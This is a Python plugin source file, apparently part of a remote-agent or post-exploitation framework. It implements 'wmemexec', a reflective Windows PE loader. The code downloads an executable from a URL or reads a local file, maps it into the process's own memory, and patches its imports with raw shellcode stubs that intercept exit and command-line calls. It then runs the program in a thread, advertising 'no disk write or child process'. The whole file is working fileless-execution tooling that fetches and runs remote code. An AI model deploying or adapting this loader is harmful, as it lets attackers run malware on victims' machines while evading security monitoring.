import ctypes as C
import gzip
import hashlib
import io
import os
import shlex
import struct
import threading
import time
import urllib.parse
import urllib.request
import zlib
PLUGIN = {
 "name": "Windows 内存执行 PE",
 "commands": ["wmemexec"],
 "platform": "windows",
 "risk": "R3",
 "description": "Reflective in-process PE loader; no disk write or child process",
 "write_disk": False,
}
_KEEP = []
_LOCK = threading.Lock()
V=C.c_void_p;I=C.c_uint32;Q=C.c_uint64;N=C.c_int;U=struct.unpack_from;P=struct.pack;S=struct.calcsize
def _win_path(value):
 text = str(value or "").strip() or "."
 return os.path.abspath(os.path.expanduser(text.replace("/", "\\")))
def _extra_args(a):
 r=a.get("argv") if a.get("argv") is not None else a.get("exec_args")
 if r is None:return []
 if isinstance(r,(list,tuple)):return [str(x) for x in r]
 out=shlex.split(str(r),posix=False)
 return [x[1:-1] if len(x)>1 and x[0]==x[-1] and x[0] in "\"'" else x for x in out]
def _quote_arg(value):
 text = str(value)
 if not text:
  return '""'
 if not any(ch in text for ch in " \t\r\n\v\""):
  return text
 out = []
 slashes = 0
 for ch in text:
  if ch == "\\":
   slashes += 1
  elif ch == '"':
   out.append("\\" * (slashes * 2 + 1))
   out.append('"')
   slashes = 0
  else:
   if slashes:
    out.append("\\" * slashes)
    slashes = 0
   out.append(ch)
 if slashes:
  out.append("\\" * (slashes * 2))
 return '"' + "".join(out) + '"'


def _cmdline(argv0, extra):
 return " ".join(_quote_arg(item) for item in ([argv0] + list(extra or [])))


def _source(args):
 max_bytes = max(1, min(int(args.get("max_bytes", 128 * 1024 * 1024)), 512 * 1024 * 1024))
 mode = str(args.get("mode") or "").strip().lower()
 url = str(args.get("url") or args.get("download_url") or args.get("server_url") or "").strip()
 path = str(args.get("path") or args.get("local_path") or args.get("server_path") or args.get("file_path") or args.get("source") or "").strip()
 if not url and path.startswith(("http://", "https://")):
  url, path = path, ""
 if mode == "url" or (not mode and url):
  if not url:
   raise ValueError("url required")
  parsed = urllib.parse.urlsplit(url)
  if parsed.scheme not in {"http", "https"} or not parsed.hostname:
   raise ValueError("bad url")
  with urllib.request.urlopen(urllib.request.Request(url), timeout=30) as response:
   data = response.read(max_bytes + 1)
  source = url
  selected_mode = "url"
 else:
  if mode not in {"", "path", "local"}:
   raise ValueError("bad mode")
  if not path:
   raise ValueError("path required")
  source = _win_path(path)
  with open(source, "rb") as handle:
   data = handle.read(max_bytes + 1)
  selected_mode = "path"
 if len(data) > max_bytes:
  raise ValueError(f"executable exceeds max_bytes ({max_bytes})")
 return selected_mode, source, data
def _decompress(data, args, max_bytes):
 mode = str(args.get("compression") or args.get("encoding") or "").strip().lower()
 if mode in {"", "none", "raw"}:
  return data
 try:
  if mode in {"zlib", "deflate"}:
   o = zlib.decompressobj()
   out = o.decompress(data, max_bytes + 1)
   if len(out) > max_bytes or o.unconsumed_tail:
    raise ValueError("too large")
   tail = o.flush()
   if len(out) + len(tail) > max_bytes:
    raise ValueError("too large")
   out += tail
  elif mode in {"gzip", "gz"}:
   with gzip.GzipFile(fileobj=io.BytesIO(data)) as g:
    out = g.read(max_bytes + 1)
    if len(out) > max_bytes or g.read(1):
     raise ValueError("too large")
  else:
   raise ValueError("bad compression " + mode)
 except ValueError:
  raise
 except Exception as exc:
  raise ValueError(f"decompression failed: {exc}") from exc
 return out
def _validate_pe(data):
 if len(data) < 64 or data[:2] != b"MZ":
  raise ValueError("not a PE executable")
 pe_offset = U("<I", data, 0x3C)[0]
 if pe_offset + 24 > len(data) or data[pe_offset:pe_offset + 4] != b"PE\x00\x00":
  raise ValueError("invalid PE header")
 machine = U("<H", data, pe_offset + 4)[0]
 expected = 0x8664 if S("P") == 8 else 0x14C
 if machine != expected:
  raise ValueError("PE architecture mismatch")
def _u32(data, offset):
 return U("<I", data, offset)[0]
def _proc_addr(gp, module, name):
 buffer = C.create_string_buffer(name if isinstance(name, bytes) else name.encode())
 return gp(V(module), C.cast(buffer, V))
def _run_in_memory(data, timeout, argv0="", extra=None):
 is64 = S("P") == 8
 pe = _u32(data, 0x3C)
 nsec = U("<H", data, pe + 6)[0]
 opt_size = U("<H", data, pe + 20)[0]
 opt = pe + 24
 magic = U("<H", data, opt)[0]
 if magic not in (0x10B, 0x20B):
  raise ValueError("bad PE optional header")
 entry = _u32(data, opt + 16)
 if magic == 0x20B:
  image_base = U("<Q", data, opt + 24)[0]
  ndirs = _u32(data, opt + 108)
  dd = opt + 112
 else:
  image_base = _u32(data, opt + 28)
  ndirs = _u32(data, opt + 92)
  dd = opt + 96
 size_image = _u32(data, opt + 56)
 size_headers = _u32(data, opt + 60)
 if not size_image or size_image > 512 * 1024 * 1024:
  raise ValueError("bad PE SizeOfImage")
 sections = []
 section_table = opt + opt_size
 for index in range(nsec):
  offset = section_table + index * 40
  vsize, vaddr, raw_size, raw_ptr = U("<IIII", data, offset + 8)
  characteristics = _u32(data, offset + 36)
  sections.append((vaddr, vsize, raw_size, raw_ptr, characteristics))
 k = C.WinDLL("kernel32", use_last_error=True)
 def bind(name, restype):
  fn = getattr(k, name)
  fn.restype = restype
  return fn
 va = bind("VirtualAlloc", V)
 vp = bind("VirtualProtect", N)
 ll = bind("LoadLibraryA", V)
 gp = bind("GetProcAddress", V)
 cth = bind("CreateThread", V)
 wo = bind("WaitForSingleObject", I)
 ge = bind("GetExitCodeThread", N)
 tt = bind("TerminateThread", N)
 ch = bind("CloseHandle", N)
 def ar(size, protection=0x04):
  address = va(None, size, 0x3000, protection)
  if not address:
   raise RuntimeError("VA failed")
  result = int(address)
  return result
 kernel32 = int(ll(b"kernel32.dll") or 0)
 eta = int(_proc_addr(gp, kernel32, b"ExitThread") or 0)
 if not eta:
  raise RuntimeError("ExitThread missing")
 es = ar(96, 0x40)
 mmod = int(ll(b"msvcrt.dll") or 0)
 faddr = int(_proc_addr(gp, mmod, b"fflush") or 0) if mmod else 0
 if is64:
  if faddr:
   ecb = (b"\x53\x48\x83\xEC\x20\x89\xCB\x31\xC9\x48\xB8" + P("<Q", faddr)
            + b"\xFF\xD0\x89\xD9\x48\xB8" + P("<Q", eta) + b"\xFF\xD0\xCC")
  else:
   ecb = b"\x48\xB8" + P("<Q", eta) + b"\xFF\xE0"
  tcb = b"\x48\x89\xD1\x48\xB8" + P("<Q", eta) + b"\xFF\xE0"
 else:
  if faddr:
   ecb = (b"\x8B\x44\x24\x04\x50\x6A\x00\xB8" + P("<I", faddr)
            + b"\xFF\xD0\x83\xC4\x04\x59\x51\xB8" + P("<I", eta) + b"\xFF\xD0\xCC")
  else:
   ecb = b"\xB8" + P("<I", eta) + b"\xFF\xE0"
  tcb = b"\x8B\x44\x24\x08\x89\x44\x24\x04\xB8" + P("<I", eta) + b"\xFF\xE0"
 C.memmove(es, ecb, len(ecb))
 ts = ar(64, 0x40)
 C.memmove(ts, tcb, len(tcb))
 argv_list = [str(argv0 or "memexec")] + [str(x) for x in (extra or [])]
 pt = Q if is64 else I
 stp = 8 if is64 else 4
 def pack(items):
  bs = [str(x).encode("mbcs", "replace") + b"\x00" for x in items]
  off = (sum(len(x) for x in bs) + 7) & ~7
  a = ar(off + (len(bs) + 1) * stp)
  cur = a
  for i, x in enumerate(bs):
   C.memmove(cur, x, len(x))
   pt.from_address(a + off + i * stp).value = cur
   cur += len(x)
  pt.from_address(a + off + len(bs) * stp).value = 0
  return a + off
 argv_array = pack(argv_list)
 env_array = pack(["%s=%s" % (k, v) for k, v in os.environ.items()])
 argc_slot = ar(8)
 I.from_address(argc_slot).value = len(argv_list)
 argv_slot = ar(8)
 pt.from_address(argv_slot).value = argv_array
 env_slot = ar(8)
 pt.from_address(env_slot).value = env_array
 command_line = _cmdline(argv_list[0], argv_list[1:])
 ansi_bytes = command_line.encode("mbcs", "replace") + b"\x00"
 ansi_buf = ar(len(ansi_bytes))
 C.memmove(ansi_buf, ansi_bytes, len(ansi_bytes))
 wide_bytes = command_line.encode("utf-16-le") + b"\x00\x00"
 wide_buf = ar(len(wide_bytes))
 C.memmove(wide_buf, wide_bytes, len(wide_bytes))
 def mkstub(target):
  code = (b"\x48\xB8" + P("<Q", int(target)) + b"\xC3") if is64 else (b"\xB8" + P("<I", int(target)) + b"\xC3")
  a = ar(32, 0x40)
  C.memmove(a, code, len(code))
  return a
 gca_stub = mkstub(ansi_buf)
 gcw_stub = mkstub(wide_buf)
 argc_fn_stub = mkstub(argc_slot)
 argv_fn_stub = mkstub(argv_slot)
 env_fn_ptr_stub = mkstub(env_array)
 env_fn_slot_stub = mkstub(env_slot)
 if is64:
  gma_code = (b"\xC7\x01" + P("<I", len(argv_list)) + b"\x48\xB8" + P("<Q", argv_array)
              + b"\x48\x89\x02\x48\xB8" + P("<Q", env_array) + b"\x49\x89\x00\x31\xC0\xC3")
 else:
  gma_code = (b"\x8B\x44\x24\x04\xC7\x00" + P("<I", len(argv_list))
              + b"\x8B\x44\x24\x08\xBA" + P("<I", argv_array)
              + b"\x89\x10\x8B\x44\x24\x0C\xBA" + P("<I", env_array) + b"\x89\x10\x31\xC0\xC3")
 gma_stub = ar(96, 0x40)
 C.memmove(gma_stub, gma_code, len(gma_code))
 base = va(V(image_base), size_image, 0x3000, 0x04)
 if not base:
  base = va(None, size_image, 0x3000, 0x04)
 if not base:
  raise RuntimeError("VA image failed")
 base = int(base)
 C.memmove(base, data, min(size_headers, len(data)))
 for vaddr, vsize, raw_size, raw_ptr, _ in sections:
  if not raw_size or raw_ptr >= len(data):
   continue
  copy_size = min(raw_size, len(data) - raw_ptr, max(0, size_image - vaddr))
  if copy_size:
   C.memmove(base + vaddr, data[raw_ptr:raw_ptr + copy_size], copy_size)
 def ru32(address):
  return I.from_address(address).value
 def directory(index):
  if index >= ndirs or dd + (index + 1) * 8 > size_headers:
   return 0, 0
  address = base + dd + index * 8
  return ru32(address), ru32(address + 4)
 delta = base - image_base
 if delta:
  rva, size = directory(5)
  offset = 0
  while rva and rva < size_image and offset + 8 <= size and rva + offset + 8 <= size_image:
   page, block = ru32(base + rva + offset), ru32(base + rva + offset + 4)
   if block < 8 or block > size - offset:
    break
   for item in range(8, block, 2):
    if rva + offset + item + 2 > size_image:
     break
    entry_word = C.c_uint16.from_address(base + rva + offset + item).value
    reloc_type = entry_word >> 12
    addr = base + page + (entry_word & 0xFFF)
    if reloc_type == 10:
     value = Q.from_address(addr).value + delta
     Q.from_address(addr).value = value & 0xFFFFFFFFFFFFFFFF
    elif reloc_type == 3:
     value = I.from_address(addr).value + delta
     I.from_address(addr).value = value & 0xFFFFFFFF
   offset += block
 import_rva, import_size = directory(1)
 if import_rva:
  if import_rva >= size_image:
   raise RuntimeError("bad import dir")
  position = import_rva
  import_limit = min(size_image, import_rva + (import_size or (size_image - import_rva)))
  while position + 20 <= import_limit:
   original_first, timestamp, forwarder, name_rva, first_thunk = (ru32(base + position + 4 * i) for i in range(5))
   if not (original_first or name_rva or first_thunk):
    break
   if name_rva >= size_image:
    raise RuntimeError("bad import name")
   dll_name = C.string_at(base + name_rva).decode("ascii", "replace")
   module = int(ll(dll_name.encode()) or 0)
   if not module:
    raise RuntimeError(f"missing DLL: {dll_name}")
   thunk = base + (original_first or first_thunk)
   iat = base + first_thunk
   while True:
    entry_value = Q.from_address(thunk).value if is64 else I.from_address(thunk).value
    if not entry_value:
     break
    if is64:
     by_ordinal = bool(entry_value & 0x8000000000000000)
     value = entry_value & 0x7FFFFFFFFFFFFFFF
    else:
     by_ordinal = bool(entry_value & 0x80000000)
     value = entry_value & 0x7FFFFFFF
    function_name = b""
    if by_ordinal:
     address = int(gp(V(module), V(value)) or 0)
    else:
     function_name = C.string_at(base + value + 2)
     lowered = function_name.lower()
     if lowered in {b"exitprocess", b"rtlexituserprocess", b"exit", b"_exit", b"_cexit", b"_amsg_exit", b"abort"}:
      address = es
     elif lowered == b"terminateprocess":
      address = ts
     elif lowered == b"getcommandlinea":
      address = gca_stub
     elif lowered == b"getcommandlinew":
      address = gcw_stub
     elif lowered == b"__getmainargs":
      address = gma_stub
     elif lowered == b"__p___argc":
      address = argc_fn_stub
     elif lowered == b"__p___argv":
      address = argv_fn_stub
     elif lowered == b"_get_initial_narrow_environment":
      address = env_fn_ptr_stub
     elif lowered == b"__p__environ":
      address = env_fn_slot_stub
     else:
      address = int(_proc_addr(gp, module, function_name) or 0)
    if not address:
     raise RuntimeError(f"missing import: {dll_name}!{function_name.decode('ascii', 'replace')}")
    if is64:
     Q.from_address(iat).value = address
    else:
     I.from_address(iat).value = address
    step = 8 if is64 else 4
    thunk += step
    iat += step
   position += 20
 for vaddr, vsize, raw_size, _, characteristics in sections:
  section_size = min(vsize or raw_size, max(0, size_image - vaddr))
  if not section_size:
   continue
  if characteristics & 0x20000000:
   protection = 0x40 if characteristics & 0x80000000 else 0x20
  else:
   protection = 0x04 if characteristics & 0x80000000 else 0x02
  old_protection = I()
  vp(V(base + vaddr), section_size, protection, C.byref(old_protection))
 tls_rva, _ = directory(9)
 if tls_rva:
  offset = tls_rva + (24 if is64 else 12)
  callbacks = Q.from_address(base + offset).value if is64 else I.from_address(base + offset).value
  if callbacks:
   index = 0
   while True:
    callback = Q.from_address(callbacks + index * 8).value if is64 else I.from_address(callbacks + index * 4).value
    if not callback:
     break
    callback_type = getattr(C,"WINFUNCTYPE",C.CFUNCTYPE)
    callback_type(None, V, C.c_uint, V)(callback)(V(base), 1, None)
    index += 1
 if not entry:
  raise ValueError("no entry point")
 wr = ar(64, 0x40)
 wrapper_code = b"\x48\x83\xEC\x28\xFF\xD1\x48\x83\xC4\x28\xC3" if is64 else b"\xFF\x54\x24\x04\xC2\x04\x00"
 C.memmove(wr, wrapper_code, len(wrapper_code))
 cp = k.CreatePipe; cp.restype = N
 gh = k.GetStdHandle; gh.restype = V
 sh = k.SetStdHandle; sh.restype = N
 pnp = k.PeekNamedPipe; pnp.restype = N
 rf = k.ReadFile; rf.restype = N
 oso = gh(-11)
 ose = gh(-12)
 pr = V()
 pw = V()
 pipe_ok = bool(cp(C.byref(pr), C.byref(pw), None, 65536))
 cs = -1
 cn = -1
 crt = None
 if pipe_ok:
  sh(-11, pw)
  sh(-12, pw)
  try:
   crt = C.WinDLL("msvcrt.dll")
   def cf(name, restype, argtypes):
    fn = getattr(crt, name)
    fn.restype = restype
    fn.argtypes = argtypes
    return fn
   dup = cf("_dup", N, [N])
   oos = cf("_open_osfhandle", N, [V, N])
   dup2 = cf("_dup2", N, [N, N])
   cfd = cf("_close", N, [N])
   cs = int(dup(1))
   newfd = int(oos(pw, 0))
   if newfd >= 0:
    if int(dup2(newfd, 1)) == 0:
     cn = newfd
    else:
     cfd(newfd)
  except Exception:
   pass
 output = bytearray()
 def rcrt():
  if crt is not None:
   try:
    if cs >= 0:
     dup2(cs, 1)
     cfd(cs)
    if cn >= 0:
     cfd(cn)
   except Exception:
    pass
 def drain_pipe():
  if not pipe_ok:
   return
  available = I(0)
  if not pnp(pr, None, 0, None, C.byref(available), None) or not available.value:
   return
  buffer = C.create_string_buffer(min(available.value, 65536))
  read_count = I(0)
  if rf(pr, C.cast(buffer, V), len(buffer), C.byref(read_count), None) and len(output) < 1048576:
   output.extend(buffer.raw[:read_count.value][:1048576 - len(output)])
 tid = I(0)
 thread = cth(None, 0, V(wr), V(base + entry), 0, C.byref(tid))
 if not thread:
  rcrt()
  if pipe_ok:
   sh(-11, V(oso) if oso else None)
   sh(-12, V(ose) if ose else None)
   ch(pr)
   if cn < 0:
    ch(pw)
  raise RuntimeError("Thread failed")
 tout = False
 try:
  dln = None if timeout is None else time.monotonic() + timeout
  while True:
   wres = wo(V(thread), 50)
   drain_pipe()
   if wres == 0:
    break
   if wres == 0x102 and (dln is None or time.monotonic() < dln):
    continue
   tout = True
   tt(V(thread), 1)
   break
  for _ in range(5):
   drain_pipe()
   time.sleep(0.01)
 finally:
  rcrt()
  if pipe_ok:
   sh(-11, V(oso) if oso else None)
   sh(-12, V(ose) if ose else None)
   if cn < 0:
    ch(pw)
 exit_code = I(0)
 ge(V(thread), C.byref(exit_code))
 ch(V(thread))
 if pipe_ok:
  drain_pipe()
  ch(pr)
 raw_output = bytes(output)
 text = raw_output.decode("utf-8", errors="replace")
 if "\ufffd" in text:
  try:
   text = raw_output.decode("mbcs", errors="replace")
  except Exception:
   pass
 return {"exit_code": int(exit_code.value), "timed_out": tout, "output": text}
def run(runtime, args):
 try:
  mode, source, data = _source(args)
  expected = str(args.get("expected_sha256") or "").strip().lower()
  if expected and hashlib.sha256(data).hexdigest() != expected:
   raise ValueError("sha256 mismatch")
  max_bytes = max(1, min(int(args.get("max_bytes", 128 * 1024 * 1024)), 512 * 1024 * 1024))
  data = _decompress(data, args, max_bytes)
  _validate_pe(data)
 except Exception as exc:
  return {"ok": False, "error": str(exc)}
 raw_timeout = args.get("timeout", 60)
 try:
  timeout_value = 0.0 if raw_timeout in (None, "") else float(raw_timeout)
 except (TypeError, ValueError):
  return {"ok": False, "error": "timeout must be a number"}
 if timeout_value < 0:
  return {"ok": False, "error": "timeout must be >= 0"}
 timeout = None if timeout_value == 0 else max(0.5, min(timeout_value, 86400.0))
 extra = _extra_args(args)
 argv0 = str(args.get("argv0") or (os.path.basename(source) if mode == "path" else os.path.basename(urllib.parse.urlsplit(source).path) or "memexec"))
 try:
  with _LOCK:
   result = _run_in_memory(data, timeout, argv0, extra)
 except Exception as exc:
  return {"ok": False, "error": f"in-memory execution failed: {exc}", "mode": mode, "source": source}
 text = str(result.get("output") or "")
 if text:
  runtime.emit(text.rstrip("\n"))
 tout = bool(result.get("timed_out"))
 exit_code = result.get("exit_code")
 if tout:
  runtime.emit(f"in-memory execution timed out after {timeout}s")
 output = {
  "ok": not tout and exit_code in (0, None),
  "mode": mode,
  "source": source,
  "size": len(data),
  "sha256": hashlib.sha256(data).hexdigest(),
  "memory_only": True,
  "in_process": True,
  "process_created": False,
  "loader": "windows-pe-reflective-inprocess",
  "argv": [argv0] + extra,
  "exit_code": exit_code,
  "timed_out": tout,
 }
 if not output["ok"] and not text:
  output["error"] = f"PE thread exited with code {exit_code}"
 return output
